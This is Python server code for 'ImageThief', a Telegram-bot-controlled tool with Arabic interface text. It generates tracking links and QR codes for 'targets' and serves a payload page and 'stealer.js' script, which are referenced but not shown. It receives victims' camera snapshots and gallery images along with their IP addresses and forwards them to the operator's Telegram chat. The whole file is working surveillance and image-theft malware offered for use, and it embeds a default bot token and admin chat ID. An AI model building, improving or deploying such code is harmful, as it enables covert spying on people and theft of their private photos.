#!/usr/bin/env python3
# ImageThief Server - Railway Edition
# يقرأ الإعدادات من Environment Variables

import asyncio
import json
import os
import base64
import aiohttp
from aiohttp import web
from datetime import datetime
from telebot.async_telebot import AsyncTeleBot
from telebot import types
import qrcode
from io import BytesIO

# ====== الإعدادات من Railway Variables ======
BOT_TOKEN = os.environ.get("BOT_TOKEN", "8614344781:AAEPfGAB74VDalorTb0cQCthchG91MynYzo")
ADMIN_CHAT_ID = os.environ.get("ADMIN_CHAT_ID", "8737132764")
PORT = int(os.environ.get("PORT", 8080))

bot = AsyncTeleBot(BOT_TOKEN)
sessions = {}

# ====== بوت تيليجرام ======
@bot.message_handler(commands=['start'])
async def start_command(message):
    markup = types.InlineKeyboardMarkup()
    markup.row(
        types.InlineKeyboardButton("📸 كاميرا", callback_data="gen_camera"),
        types.InlineKeyboardButton("🖼 معرض", callback_data="gen_gallery")
    )
    markup.row(
        types.InlineKeyboardButton("👁 كاميرا + معرض", callback_data="gen_both")
    )
    markup.row(
        types.InlineKeyboardButton("📊 الجلسات النشطة", callback_data="list_sessions")
    )
    
    await bot.send_message(
        message.chat.id,
        """
╔══════════════════════╗
║   📸 ImageThief v3.0  ║
║   Architect Edition   ║
║   Railway Deployed    ║
╚══════════════════════╝

🎯 **مرحباً سيدي المطور**

اختر نوع الهجوم:
        """,
        reply_markup=markup,
        parse_mode="HTML"
    )

@bot.callback_query_handler(func=lambda call: True)
async def handle_buttons(call):
    if call.data == "gen_camera":
        await generate_link(call.message, "camera")
    elif call.data == "gen_gallery":
        await generate_link(call.message, "gallery")
    elif call.data == "gen_both":
        await generate_link(call.message, "both")
    elif call.data == "list_sessions":
        await list_active_sessions(call.message)
    elif call.data.startswith("view_"):
        session_id = call.data.replace("view_", "")
        await view_session_images(call.message, session_id)

async def generate_link(message, mode):
    session_id = os.urandom(8).hex()
    
    railway_url = os.environ.get("RAILWAY_PUBLIC_DOMAIN", "")
    if not railway_url:
        railway_url = f"localhost:{PORT}"
    else:
        railway_url = f"https://{railway_url}"
    
    payload_url = f"{railway_url}/page/{session_id}"
    
    sessions[session_id] = {
        'mode': mode,
        'images': [],
        'created': datetime.now().isoformat(),
        'user_agent': '',
        'ip': ''
    }
    
    qr = qrcode.QRCode(version=1, box_size=10, border=4)
    qr.add_data(payload_url)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    
    bio = BytesIO()
    img.save(bio, 'PNG')
    bio.seek(0)
    
    await bot.send_photo(
        message.chat.id,
        bio,
        caption=f"""
🔗 **تم توليد رابط جديد**

📋 **Session ID:** `{session_id}`
🎯 **النوع:** {mode}
📱 **رابط الهدف:** 
`{payload_url}`

⏳ في انتظار اتصال الهدف...
        """,
        parse_mode="HTML"
    )

async def list_active_sessions(message):
    if not sessions:
        await bot.send_message(message.chat.id, "❌ لا توجد جلسات نشطة")
        return
    
    markup = types.InlineKeyboardMarkup()
    for session_id, data in sessions.items():
        image_count = len(data['images'])
        markup.add(
            types.InlineKeyboardButton(
                f"🔹 {session_id[:8]}... ({image_count} صورة) - {data.get('ip', 'مجهول')}",
                callback_data=f"view_{session_id}"
            )
        )
    
    await bot.send_message(
        message.chat.id,
        f"📊 **الجلسات النشطة:** {len(sessions)}",
        reply_markup=markup,
        parse_mode="HTML"
    )

async def view_session_images(message, session_id):
    if session_id not in sessions:
        await bot.send_message(message.chat.id, "❌ الجلسة غير موجودة")
        return
    
    session = sessions[session_id]
    images = session['images']
    
    if not images:
        await bot.send_message(message.chat.id, "📭 لا توجد صور بعد")
        return
    
    await bot.send_message(
        message.chat.id,
        f"📸 جاري إرسال {min(len(images), 10)} صورة..."
    )
    
    for i, img_data in enumerate(images[-10:]):
        try:
            img_bytes = base64.b64decode(img_data['data'])
            await bot.send_photo(
                message.chat.id,
                img_bytes,
                caption=f"📸 صورة {i+1} | {img_data['timestamp']} | {session.get('ip', 'مجهول')}"
            )
        except:
            pass

# ====== خادم الويب ======
async def serve_page(request):
    session_id = request.match_info.get('session_id', '')
    
    with open('payload.html', 'r', encoding='utf-8') as f:
        html = f.read()
    
    railway_url = os.environ.get("RAILWAY_PUBLIC_DOMAIN", "")
    if railway_url:
        railway_url = f"https://{railway_url}"
    else:
        railway_url = f"http://localhost:{PORT}"
    
    html = html.replace('{{SESSION_ID}}', session_id)
    html = html.replace('{{WEBHOOK_URL}}', railway_url)
    
    return web.Response(text=html, content_type='text/html')

async def serve_image_stealer_js(request):
    with open('image_stealer.js', 'r', encoding='utf-8') as f:
        js = f.read()
    return web.Response(text=js, content_type='application/javascript')

async def receive_image(request):
    session_id = request.match_info.get('session_id', '')
    
    try:
        data = await request.json()
        
        if session_id in sessions:
            sess = sessions[session_id]
            sess['ip'] = request.remote
            
            if 'user_agent' in data:
                sess['user_agent'] = data['user_agent']
            
            if 'images' in data:
                for img in data['images']:
                    sess['images'].append({
                        'data': img['data'],
                        'timestamp': img.get('timestamp', datetime.now().isoformat())
                    })
                    
                    try:
                        img_bytes = base64.b64decode(img['data'])
                        await bot.send_photo(
                            ADMIN_CHAT_ID,
                            img_bytes,
                            caption=f"""
📸 **صورة جديدة!**
🆔 Session: `{session_id}`
📍 IP: `{request.remote}`
📱 Source: {img.get('source', 'unknown')}
⏰ Time: {img.get('timestamp', 'N/A')}
                            """,
                            parse_mode="HTML"
                        )
                    except Exception as e:
                        print(f"Error sending to Telegram: {e}")
        
        return web.json_response({'status': 'success'})
        
    except Exception as e:
        return web.json_response({'status': 'error', 'message': str(e)})

async def receive_single_image(request):
    session_id = request.match_info.get('session_id', '')
    
    try:
        data = await request.json()
        
        if session_id in sessions:
            img_bytes = base64.b64decode(data['image'])
            
            sessions[session_id]['images'].append({
                'data': data['image'],
                'timestamp': datetime.now().isoformat(),
                'source': 'camera'
            })
            
            await bot.send_photo(
                ADMIN_CHAT_ID,
                img_bytes,
                caption=f"""
📷 **لقطة كاميرا مباشرة!**
🆔 Session: `{session_id}`
📍 IP: `{request.remote}`
⏰ Time: {datetime.now().isoformat()}
                """,
                parse_mode="HTML"
            )
        
        return web.json_response({'status': 'success'})
        
    except Exception as e:
        return web.json_response({'status': 'error'})

async def track_session(request):
    session_id = request.match_info.get('session_id', '')
    
    if session_id in sessions:
        return web.json_response(sessions[session_id])
    return web.json_response({'error': 'Session not found'})

async def index(request):
    return web.Response(text="""
    ╔══════════════════════╗
    ║  ImageThief Active   ║
    ║  Architect Terminal  ║
    ║  Railway Deployed    ║
    ╚══════════════════════╝
    """, content_type='text/plain')

app = web.Application()
app.router.add_get('/', index)
app.router.add_get('/page/{session_id}', serve_page)
app.router.add_get('/stealer.js', serve_image_stealer_js)
app.router.add_post('/upload/{session_id}', receive_image)
app.router.add_post('/snap/{session_id}', receive_single_image)
app.router.add_get('/track/{session_id}', track_session)

async def start_servers():
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, '0.0.0.0', PORT)
    await site.start()
    print(f"🚀 ImageThief Server running on port {PORT}")
    
    await bot.remove_webhook()
    await bot.polling(non_stop=True)

if __name__ == '__main__':
    asyncio.run(start_servers())